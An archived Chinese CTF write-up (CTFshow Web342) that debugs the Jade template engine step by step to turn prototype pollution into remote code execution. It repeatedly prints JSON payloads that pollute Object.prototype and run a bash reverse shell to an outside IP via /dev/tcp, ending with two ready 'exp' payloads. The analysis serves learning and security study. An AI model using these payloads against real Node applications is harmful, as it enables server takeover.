---
title: jade原型链污染RCE
author: yring
blog_name: yring
blog_url: https://yring-me.com/
source_url: https://yring-me.com/2023/10/24/jade_prototype
published_at: '2023-10-24'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- Web
- prototype
summary: 题源CTF SHOW Web342
license: 版权归原作者所有
content_hash: sha256:a9494a07179f32cfb4cb5faf773c8ae241571c857bc70d288b532ba9096beda6
---

> **原文标题**：jade原型链污染RCE
> **作者 / 博客**：yring（[yring](https://yring-me.com/)）
> **原文链接**：<https://yring-me.com/2023/10/24/jade_prototype>
> **发布日期**：2023-10-24 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

题源CTF SHOW Web342

## 1.分析

下载源码，拖入IDEA，在`bin/www.js`启动调试，在`routes/index.js`下断点，然后访问`127.0.0.1:3000`，触发断点，开始调试

![](./images/01.webp)

跟入`res.render`函数

![](./images/02.webp)

继续跟入`app.render`函数

![](./images/03.webp)

继续跟入`tryRender`函数

![](./images/04.webp)

继续跟入`view.render`函数

![](./images/05.webp)

继续跟入`this.engine`函数

![](./images/06.webp)

继续跟入`exports.renderFile`函数

![](./images/07.webp)

走一个小递归，然后进入`handleTemplateCache`函数

![](./images/08.webp)

跟进`exports.compile`函数

![](./images/09.webp)

重点关注204行的`parse`函数，这个函数返回值给`parsed`，然后`parsed`拼接进`fn`，`fn`再送进218行的`Function`执行，那么就要想办法让`parsed`代入我们自己的命令，跟入`parse`函数

![](./images/10.webp)

这里先走104行的`parse`函数，再走114行的`compile`函数，得到的js拼接进body然后返回

![](./images/11.webp)

104行的`parse`函数操作空间不大，跟进114行的`compile`函数

![](./images/12.webp)

继续跟进66行的`this.visit`函数

![](./images/13.webp)

发现有可控的地方，只要能进入198行的语句，就可以把`node.line`push进buf。

对这个`this.debug`进行溯源跟踪，查看是否可控，确保其一定能进入`if`判断

在由`this.engine`进入的函数里出现相关字段

![](./images/14.webp)

且是`undefined`，也就是可以污染，继续往下跟进,看哪里赋值给`this`

最终发现是在`index.js/parse()`函数里的111行，创建了一个`compile`对象时给的值

![](./images/15.webp)

跟进去查看

![](./images/16.webp)

正好，还是`undefined`，而且赋值也简单，因此可以构造exp确保`this.debug`为true

这里顺带把`line`也一起污染了，这样可以保证后期的payload一定能执行

```js
{"__proto__":{"__proto__":{"compileDebug":1,"line":"global.process.mainModule.require('child_process').execSync('bash -c \"bash -i >& /dev/tcp/47.106.95.62/3389 0>&1\"')}}}
```

随便找一个对象，查看它的原型，看看是否污染成功

![](./images/17.webp)

可以发现，`object`以及带上被污染的属性了，继续往下走

![](./images/18.webp)

`node.line`也如预期一样被污染，继续执行

报错

![](./images/19.webp)

依据报错信息，进入`compiler.js`的225行查看

![](./images/20.webp)

调试发现，当`node`为刚刚污染的语句时，`node.type`为`undefined`，进而引发报错

![](./images/21.webp)

考虑继续污染`node.type`，那就直接污染成`Block`吧，跟上一个节点一样

```js
{"__proto__":{"__proto__":{"type":"Block","compileDebug":1,"line":"global.process.mainModule.require('child_process').execSync('bash -c \"bash -i >& /dev/tcp/47.106.95.62/3389 0>&1\"')"}}}
```

继续报错

![](./images/22.webp)

跟入`compiler.js`的283行查看

![](./images/23.webp)

就是283行那几句出问题，那就继续污染这几个变量

```js
{"__proto__":{"__proto__":{"nodes":0,"length":0,"escape":0,"pp":0,"type":"Block","compileDebug":1,"line":"global.process.mainModule.require('child_process').execSync('bash -c \"bash -i >& /dev/tcp/47.106.95.62/3389 0>&1\"')"}}}
```

继续报错

![](./images/24.webp)

前4点依旧处于`jade`模块，在`jade`模块中，最终报错点在`index.js`的149行

![](./images/25.webp)

尝试污染`options.self`为true，进而避免进入149行，看能不能解决此问题

```js
{"__proto__":{"__proto__":{"self":1,"nodes":0,"length":0,"escape":0,"pp":0,"type":"Block","compileDebug":1,"line":"global.process.mainModule.require('child_process').execSync('bash -c \"bash -i >& /dev/tcp/47.106.95.62/3389 0>&1\"')"}}}
```

Bingo!，成功弹shell

![](./images/26.webp)

## 2.exp

```js
{"__proto__":{"__proto__":{"self":1,"nodes":0,"length":0,"escape":0,"pp":0,"type":"Block","compileDebug":1,"line":"global.process.mainModule.require('child_process').execSync('bash -c \"bash -i >& /dev/tcp/47.106.95.62/3389 0>&1\"')"}}}
```

也有更稍微简短的exp（也就是换了一个Block节点）

```js
{"__proto__":{"__proto__":{"self":1,"type":"Code"，"compileDebug":1,"line":"global.process.mainModule.require('child_process').execSync('bash -c \"bash -i >& /dev/tcp/47.106.95.62/3389 0>&1\"')"}}}
```

NOTE：如果POST的数据没有接收到，看看HTTP头有没有`Content-Type: application/json`，没有的话加一个（本地做的时候，没有这个字段）
